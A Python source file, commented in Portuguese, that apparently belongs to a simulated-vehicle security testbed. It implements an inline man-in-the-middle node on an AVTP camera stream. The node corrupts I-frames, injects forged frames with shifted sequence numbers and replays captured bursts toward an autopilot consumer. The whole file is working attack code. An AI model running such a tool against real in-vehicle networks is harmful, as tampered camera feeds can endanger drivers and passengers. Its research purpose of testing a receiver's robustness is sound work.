#!/usr/bin/env python3
"""
corrupted_node.py — Nó atacante EM LINHA (man-in-the-middle) na rede AVTP
==========================================================================
Agora é um nó próprio da rede, posicionado ENTRE o
sender (câmera do CARLA) e o switch (br0). Aqui a corrupção vai
de fato PARA A REDE: o quadro remontado é reenviado ao switch, então quem
lê do br0 — inclusive o camera_autopilot.py — recebe a versão adulterada.

    sensors/camera.py (CARLA_client_module.py) [raiz]
        H.264 -> MPEG-TS -> AVTP, envia por veth-s
            │
            ▼
    corrupted_node.py [raiz]  ←── você está aqui
        socket RAW RX em veth-s-cn (a ÚNICA ponta ligada ao sender)
        parse_mpegts_stream_packet() -> ts_data
        se LIGADO: maybe_corrupt(ts_data) + splice_ts_payload() remonta o
                   pacote bruto, no mesmo offset de onde o TS veio
        socket RAW TX em veth-cn -> switch (br0)
            │
            ▼
    switch [netns "switch"] — bridge br0 (MAC multicast -> flood)
            ├── veth-r  [netns "receiver"]   monitor ffplay opcional
            └── veth-a  [raiz]               camera_autopilot.py (vítima)

Como o sender só alcança o switch ATRAVÉS deste nó, ele está sempre no
caminho: quando DESLIGADO, repassa cada quadro intacto (pass-through);
quando LIGADO, corrompe os I-frames detectados e repassa o resto intacto.
O stream nunca para por causa do liga/desliga — só muda se os quadros saem
limpos ou adulterados.

Liga/desliga:
    kill -USR1 <pid>          : alterna corrupção ligada/desligada em tempo real
    --inject                  : começa já injetando quadros forjados
                                (default: começa desligado)
    kill -USR2 <pid>          : alterna injeção ligada/desligada em tempo real
    kill -HUP  <pid>          : dispara UM replay da última rajada (I-frame)
                                capturada (precisa de --replay-capture)
    (o PID é impresso ao subir)

Três ataques independentes, todos operando no mesmo caminho em linha:
    corrupção : muta bytes de um pacote QUE JÁ VEIO do sender (payload TS).
    injeção   : fabrica e manda quadros EXTRAS que o sender nunca mandou
                (clona o último quadro legítimo visto, com sequence_num
                fora de ordem).
    replay    : reenvia, mais tarde, uma rajada de quadros LEGÍTIMOS já
                encaminhados antes (mesmos sequence_num originais — a
                duplicata clássica de um ataque de replay).

Uso (precisa de root — sockets RAW):
    sudo -E PYTHONPATH=. "$CONDA_PREFIX/bin/python" avtp_network/corrupted_node.py \\
        -i veth-s-cn -o veth-cn --corrupt-mode syncbyte

    # começar limpo e ligar o ataque depois:
    sudo -E PYTHONPATH=. "$CONDA_PREFIX/bin/python" avtp_network/corrupted_node.py &
    sudo kill -USR1 $!     # liga; de novo, desliga

As interfaces veth-s-cn (RX) e veth-cn (TX) são criadas por
avtp_network/setup.sh.
"""
from __future__ import annotations

import argparse
import signal
import socket
import sys
import threading
import time
from datetime import datetime
from pathlib import Path

# Garante que a raiz do projeto (pasta-mãe de avtp_network/) está no
# sys.path, independente do PYTHONPATH do shell/sudo.
_PROJECT_ROOT = str(Path(__file__).resolve().parent.parent)
if _PROJECT_ROOT not in sys.path:
    sys.path.insert(0, _PROJECT_ROOT)

from avtp_network.avtp import (
    AVTP_ETHERTYPE,
    parse_mpegts_stream_packet,
    splice_ts_payload,
)
from corruption import CorruptionTester, CorruptionMode


# ── Parâmetros da recepção/encaminhamento AVTP (sockets RAW) ──────────────
AVTP_MIN_PACKET_SIZE = 238        # Ethernet 14B + AVTP 24B + CIP 8B + SPH 4B + TS 188B
AVTP_RECV_SIZE = 2048             # maior que qualquer quadro AVTP do projeto (MTU 1500)
AVTP_RCVBUF = 16 * 1024 * 1024    # buffer de recepção no kernel — mesma folga do antigo receiver
AVTP_RECV_TIMEOUT = 0.5           # s — acorda o laço de RX pra checar o stop


def parse_args():
    parser = argparse.ArgumentParser(
        description="Nó atacante em linha: lê o AVTP do sender, (opcionalmente) corrompe "
                    "os I-frames e reenvia ao switch."
    )
    parser.add_argument("-i", "--in-interface", default="veth-s-cn",
                         help="Interface ligada ao SENDER, de onde os quadros são lidos "
                              "(default: veth-s-cn)")
    parser.add_argument("-o", "--out-interface", default="veth-cn",
                         help="Interface ligada ao SWITCH (br0), por onde os quadros "
                              "(limpos ou corrompidos) são reenviados (default: veth-cn)")

    # ── Parâmetros da corrupção (iguais aos do antigo --corrupt-test) ──────
    parser.add_argument("--corrupt-mode", choices=[m.value for m in CorruptionMode], default="syncbyte",
                         help="Tipo de corrupção: syncbyte | zero | bitflip (default: syncbyte).")
    parser.add_argument("--corrupt-iframe-threshold", type=int, default=150,
                         help="Nº de pacotes AVTP na rajada a partir do qual ela é classificada "
                              "como I-frame (default: 150).")
    parser.add_argument("--corrupt-gap-ms", type=float, default=4.0,
                         help="Gap (ms) entre pacotes que sinaliza início de nova rajada/frame "
                              "(default: 4.0).")

    # ── Injeção de pacotes forjados ───────────────────────────────────────
    parser.add_argument("--inject", action="store_true",
                         help="Começa com a injeção de quadros forjados LIGADA. Sem isto, "
                              "sobe desligada até receber SIGUSR2.")
    parser.add_argument("--inject-interval-s", type=float, default=0.02,
                         help="Intervalo (s) entre cada quadro forjado injetado "
                              "(default: 2.0).")

    # ── Replay de rajada capturada ────────────────────────────────────────
    parser.add_argument("--replay-capture", action="store_true",
                         help="Mantém em memória a última rajada encaminhada, "
                              "pronta pra ser reenviada com 'kill -HUP <pid>'. Sem isto, "
                              "SIGHUP não tem o que reenviar.")

    # ── Saídas opcionais de monitoramento ────────────────────────────────
    parser.add_argument("--display", action="store_true",
                         help="Abre uma janela ffplay mostrando o stream que está sendo "
                              "ENCAMINHADO (já com a corrupção, se ligada). Precisa de DISPLAY.")
    parser.add_argument("--output-dir", default=None,
                         help="Se passado, grava em disco (.ts) o stream encaminhado.")
    return parser.parse_args()


class CorruptedNode:
    def __init__(self, args):
        self.in_interface = args.in_interface
        self.out_interface = args.out_interface
        self.running = True

        # Estado do ataque (alternado por SIGUSR1). Bool é atribuído
        # atomicamente, então o handler de sinal pode trocá-lo sem lock.
        self.corrupt_enabled = False

        # O harness de corrupção é sempre construído; só é CHAMADO quando
        # corrupt_enabled. Assim o liga/desliga não recria o estado de
        # detecção de rajada.
        self.tester = CorruptionTester(
            gap_threshold=args.corrupt_gap_ms / 1000.0,
            iframe_pkt_threshold=args.corrupt_iframe_threshold,
            mode=CorruptionMode(args.corrupt_mode),
            enabled=True,
        )

        # ── Injeção de pacotes forjados (alternada por SIGUSR2) ───────────
        # Clona o ÚLTIMO quadro legítimo visto e manda cópias com sequence_num fora de
        # ordem, numa thread própria, independente do que está chegando no
        # RX — a injeção não é uma reação a tráfego recebido.
        self.inject_enabled = args.inject
        self.inject_interval_s = args.inject_interval_s
        self.packets_injected = 0
        self._last_raw_pkt: bytes | None = None
        self._injector_thread = threading.Thread(target=self._injector_loop, daemon=True)
        self._injector_thread.start()

        # ── Captura pra replay (disparada por SIGHUP) ─────────────────────
        # Delimita rajadas (frames) pelo mesmo gap de tempo que o
        # CorruptionTester usa, mas de forma independente dele — assim
        # funciona mesmo com a corrupção desligada. Guarda só a ÚLTIMA
        # rajada completa; ao receber SIGHUP, reenvia-a com os MESMOS
        # sequence_num originais (duplicata clássica de replay).
        self.replay_capture_enabled = args.replay_capture
        self.packets_replayed = 0
        self._replay_gap_threshold = 0.004  # 4ms, igual ao default do CorruptionTester
        self._replay_last_arrival: float | None = None
        self._replay_current_burst: list[bytes] = []
        self._last_completed_burst: list[bytes] = []

        # Estatísticas
        self.packets_received = 0
        self.packets_forwarded = 0
        self.packets_corrupted = 0
        self.last_sequence_num = None
        self.packets_lost = 0
        self.start_time = time.time()

        self.rx_sock: socket.socket | None = None
        self.tx_sock: socket.socket | None = None

        # ── Monitor opcional (ffplay / arquivo) ──────────────────────────
        self.out_file = None
        if args.output_dir:
            out_dir = Path(args.output_dir)
            out_dir.mkdir(parents=True, exist_ok=True)
            ts = datetime.now().strftime("%Y-%m-%d_%H:%M:%S")
            path = out_dir / f"forwarded_stream_{ts}.ts"
            self.out_file = open(path, "wb")
            print(f"  [i] Cópia em disco do stream encaminhado: {path.resolve()}")

        self.display = args.display
        self.ffplay_proc = None
        self._write_queue = None
        self._writer_thread = None
        if self.display:
            self._start_ffplay()

    # ------------------------------------------------------------------
    # Sockets RAW
    # ------------------------------------------------------------------

    def _open_rx(self) -> socket.socket:
        """Socket de leitura na ponta ligada ao sender, filtrando EtherType AVTP."""
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(AVTP_ETHERTYPE))
        try:
            s.bind((self.in_interface, AVTP_ETHERTYPE))
            s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, AVTP_RCVBUF)
            s.settimeout(AVTP_RECV_TIMEOUT)
        except OSError:
            s.close()
            raise
        return s

    def _open_tx(self) -> socket.socket:
        """Socket de escrita na ponta ligada ao switch (br0). Proto 0: o quadro
        já carrega seu próprio EtherType e MAC de origem/destino."""
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        try:
            s.bind((self.out_interface, 0))
        except OSError:
            s.close()
            raise
        return s

    # ------------------------------------------------------------------
    # Liga/desliga via sinal
    # ------------------------------------------------------------------

    def toggle_inside_corruption(self, *_):
        self.corrupt_enabled = not self.corrupt_enabled
        estado = "LIGADA" if self.corrupt_enabled else "DESLIGADA (pass-through)"
        print(f"\n[corrupted_node] {time.strftime('%H:%M:%S')} "
              f"Corrupção agora: {estado}\n")

    def toggle_inject(self, *_):
        self.inject_enabled = not self.inject_enabled
        estado = "LIGADA" if self.inject_enabled else "DESLIGADA"
        print(f"\n[corrupted_node] {time.strftime('%H:%M:%S')} "
              f"Injeção agora: {estado}\n")

    # ------------------------------------------------------------------
    # Injeção de pacotes forjados
    # ------------------------------------------------------------------

    def _injector_loop(self):
        """Roda numa thread própria: a cada inject_interval_s, se ligado e
        já houver um quadro legítimo pra servir de molde, injeta uma cópia
        forjada. Independente do laço de RX — a injeção não reage a nada
        que chegue, ela simplesmente acontece no intervalo configurado."""
        while self.running:
            time.sleep(self.inject_interval_s)
            if self.inject_enabled and self._last_raw_pkt is not None:
                self._inject_frame()

    def _inject_frame(self):
        # Clona o último quadro legítimo (mesmo Ethernet/AVTP/CIP header,
        # mesmo MAC de origem e stream_id) e desloca o sequence_num pra
        # fora da ordem esperada — testa se quem consome (camera_autopilot)
        # valida continuidade de sequência ou só decodifica cegamente
        # qualquer coisa com o stream_id certo.
        forged = bytearray(self._last_raw_pkt)
        forged[16] = (forged[16] + 77) & 0xFF   # sequence_num do AVTP (byte 16)
        forged_pkt = bytes(forged)
        self._forward(forged_pkt)
        self.packets_injected += 1
        

    # ------------------------------------------------------------------
    # Replay de rajada capturada
    # ------------------------------------------------------------------

    def _capture_for_replay(self, pkt: bytes):
        now = time.time()
        if (self._replay_last_arrival is not None
                and (now - self._replay_last_arrival) > self._replay_gap_threshold
                and self._replay_current_burst):
            # Gap > limiar: a rajada anterior terminou. Vira a "última
            # rajada completa" disponível pra replay.
            self._last_completed_burst = self._replay_current_burst
            self._replay_current_burst = []
        self._replay_last_arrival = now
        self._replay_current_burst.append(pkt)

    def replay_last_burst(self, *_):
        burst = list(self._last_completed_burst)
        if not burst:
            print(f"\n[corrupted_node] {time.strftime('%H:%M:%S')} "
                  f"Replay pedido, mas ainda não há rajada completa capturada "
                  f"(precisa de --replay-capture e de uma rajada inteira já ter passado).\n")
            return
        print(f"\n[corrupted_node] {time.strftime('%H:%M:%S')} "
              f"Replay: reenviando rajada capturada ({len(burst)} pacotes, "
              f"mesmos sequence_num originais)...\n")
        threading.Thread(target=self._do_replay, args=(burst,), daemon=True).start()

    def _do_replay(self, burst: list[bytes]):
        for pkt in burst:
            self._forward(pkt)
            self.packets_replayed += 1
            time.sleep(0.0003)  # aproxima o espaçamento intra-rajada real (sub-ms)

    # ------------------------------------------------------------------
    # Monitor ffplay (opcional)
    # ------------------------------------------------------------------

    def _start_ffplay(self):
        import subprocess
        import queue
        cmd = [
            "ffplay", "-hide_banner", "-loglevel", "error",
            "-window_title", "corrupted_node — stream ENCAMINHADO",
            "-probesize", "250000", "-analyzeduration", "500000",
            "-fflags", "nobuffer+fastseek", "-flags", "low_delay",
            "-framedrop", "-f", "mpegts", "-i", "pipe:0", "-an",
        ]
        try:
            self.ffplay_proc = subprocess.Popen(
                cmd, stdin=subprocess.PIPE, stdout=subprocess.DEVNULL,
                stderr=None, bufsize=0,
            )
        except FileNotFoundError:
            print("  [!] ffplay não encontrado — seguindo sem janela de vídeo.")
            self.display = False
            return
        self._write_queue = queue.Queue()
        self._writer_thread = threading.Thread(target=self._writer_loop, daemon=True)
        self._writer_thread.start()

    def _writer_loop(self):
        while True:
            chunk = self._write_queue.get()
            if chunk is None:
                break
            try:
                if self.ffplay_proc and self.ffplay_proc.poll() is None:
                    self.ffplay_proc.stdin.write(chunk)
                    self.ffplay_proc.stdin.flush()
            except (BrokenPipeError, OSError):
                pass

    def _monitor(self, ts_data: bytes):
        if self.out_file:
            self.out_file.write(ts_data)
        if self.display and self._write_queue is not None:
            self._write_queue.put(ts_data)

    # ------------------------------------------------------------------
    # Caminho principal: lê, (corrompe), reenvia
    # ------------------------------------------------------------------

    def handle_packet(self, raw_pkt: bytes):
        # Quadro curto demais pra conter um bloco TS: repassa intacto e sai.
        if len(raw_pkt) < AVTP_MIN_PACKET_SIZE:
            self._forward(raw_pkt)
            return

        ts_data = parse_mpegts_stream_packet(raw_pkt)
        if ts_data is None:
            # Sem sync byte 0x47 no offset esperado — não dá pra corromper
            # com segurança; repassa o bruto pra não furar o stream.
            self._forward(raw_pkt)
            return

        # Detecção de perda pelo sequence_num do AVTP (byte 16).
        current_seq = raw_pkt[16]
        if self.last_sequence_num is not None:
            expected = (self.last_sequence_num + 1) & 0xFF
            if current_seq != expected:
                self.packets_lost += (current_seq - expected) & 0xFF
        self.last_sequence_num = current_seq
        self.packets_received += 1

        # Corrupção só quando LIGADO. maybe_corrupt decide, pelo tamanho da
        # rajada, se este pacote é de I-frame; se for, splice_ts_payload
        # REMONTA o pacote bruto com o TS adulterado no mesmo offset.
        forward_pkt = raw_pkt
        if self.corrupt_enabled:
            corrupted_ts, was_corrupted = self.tester.maybe_corrupt(ts_data)
            if was_corrupted:
                forward_pkt = splice_ts_payload(raw_pkt, corrupted_ts)
                ts_data = corrupted_ts
                self.packets_corrupted += 1

        # Passa o ts_data já calculado (e já corrompido, se for o caso) pro forward 
        self._forward(forward_pkt, ts_data)

        # Molde pra injeção: sempre o último quadro realmente encaminhado
        self._last_raw_pkt = forward_pkt

        # Captura pra replay, independente do estado da corrupção.
        if self.replay_capture_enabled:
            self._capture_for_replay(forward_pkt)

        if self.packets_received % 500 == 0:
            elapsed = time.time() - self.start_time
            rate = (self.packets_forwarded / elapsed) if elapsed > 0 else 0.0
            estado = "ON" if self.corrupt_enabled else "off"
            inj_estado = "ON" if self.inject_enabled else "off"
            print(f"  [MITM corrupt={estado} inject={inj_estado}] RX={self.packets_received:>6}"
                  f" | FWD={self.packets_forwarded:>6}"
                  f" | corrompidos={self.packets_corrupted:>5}"
                  f" | injetados={self.packets_injected:>4}"
                  f" | replayed={self.packets_replayed:>4}"
                  f" | perdas_RX={self.packets_lost:>4}"
                  f" | {rate:>5.0f} pkt/s")

    def _forward(self, pkt: bytes, ts_data: bytes | None = None):
        if self.tx_sock is None:
            return
        try:
            self.tx_sock.send(pkt)

            # Quem já tem o ts_data em mãos (handle_packet, que já extraiu/
            # corrompeu antes de chamar aqui) passa ele direto — só quem não
            # tem (injeção, replay, que só lidam com o quadro bruto) cai no
            # parse de fallback.
            monitor_ts = ts_data if ts_data is not None else parse_mpegts_stream_packet(pkt)
            if monitor_ts is not None:
                self._monitor(monitor_ts)

            self.packets_forwarded += 1
        except OSError as e:
            print(f"  [!] Falha ao reenviar quadro em {self.out_interface}: {e}")

    # ------------------------------------------------------------------

    def run(self):
        try:
            self.tx_sock = self._open_tx()
        except OSError as e:
            print(f"  [!] Erro ao abrir socket TX em '{self.out_interface}': {e}")
            return
        try:
            self.rx_sock = self._open_rx()
        except OSError as e:
            print(f"  [!] Erro ao abrir socket RX em '{self.in_interface}': {e}")
            return

        import os
        print("=" * 65)
        print("  corrupted_node — nó atacante em linha (AVTP MITM)")
        print("=" * 65)
        print(f"  RX (sender) : {self.in_interface}")
        print(f"  TX (switch) : {self.out_interface}")
        print(f"  Corrupção   : {'LIGADA' if self.corrupt_enabled else 'desligada (pass-through)'}"
              f"  |  modo={self.tester.mode.value}")
        print(f"  Injeção     : {'LIGADA' if self.inject_enabled else 'desligada'}"
              f"  |  intervalo={self.inject_interval_s}s")
        print(f"  Replay-cap. : {'ligada' if self.replay_capture_enabled else 'desligada'}")
        print(f"  PID         : {os.getpid()}")
        print(f"    sudo kill -USR1 {os.getpid()}   # liga/desliga corrupção")
        print(f"    sudo kill -USR2 {os.getpid()}   # liga/desliga injeção")
        print(f"    sudo kill -HUP  {os.getpid()}   # dispara 1 replay da última rajada")
        print("=" * 65)
        print("  Encaminhando quadros do sender para o switch... (Ctrl-C pra sair)\n")

        while self.running:
            try:
                raw_pkt, _ = self.rx_sock.recvfrom(AVTP_RECV_SIZE)
            except socket.timeout:
                continue
            except OSError as e:
                print(f"  [!] Erro de recepção em {self.in_interface}: {e}")
                break
            self.handle_packet(raw_pkt)

        self.close()

    def close(self):
        self.running = False
        if self._write_queue is not None:
            self._write_queue.put(None)
        if self._writer_thread is not None:
            self._writer_thread.join(timeout=2)
        if self.out_file:
            self.out_file.close()
        if self.ffplay_proc:
            try:
                if self.ffplay_proc.stdin:
                    self.ffplay_proc.stdin.close()
                self.ffplay_proc.terminate()
                self.ffplay_proc.wait(timeout=1)
            except Exception:
                pass
        for s in (self.rx_sock, self.tx_sock):
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass

        elapsed = time.time() - self.start_time
        print("\n" + "=" * 65)
        print("  corrupted_node — resumo")
        print("=" * 65)
        print(f"  Pacotes recebidos   : {self.packets_received}")
        print(f"  Pacotes encaminhados: {self.packets_forwarded}")
        print(f"  Pacotes corrompidos : {self.packets_corrupted}")
        print(f"  Pacotes injetados   : {self.packets_injected}")
        print(f"  Pacotes replayed    : {self.packets_replayed}")
        print(f"  Perdas na recepção  : {self.packets_lost}")
        print(f"  Tempo               : {elapsed:.2f} s")
        print("=" * 65)
        if self.packets_corrupted:
            print(self.tester.summary())


def main():
    args = parse_args()
    node = CorruptedNode(args)

    def _sigint(*_):
        node.running = False
    signal.signal(signal.SIGINT, _sigint)
    signal.signal(signal.SIGTERM, _sigint)
    signal.signal(signal.SIGUSR1, node.toggle_inside_corruption)         # liga/desliga corrupção
    signal.signal(signal.SIGUSR2, node.toggle_inject)  # liga/desliga injeção
    signal.signal(signal.SIGHUP, node.replay_last_burst)  # dispara 1 replay

    node.run()


if __name__ == "__main__":
    main()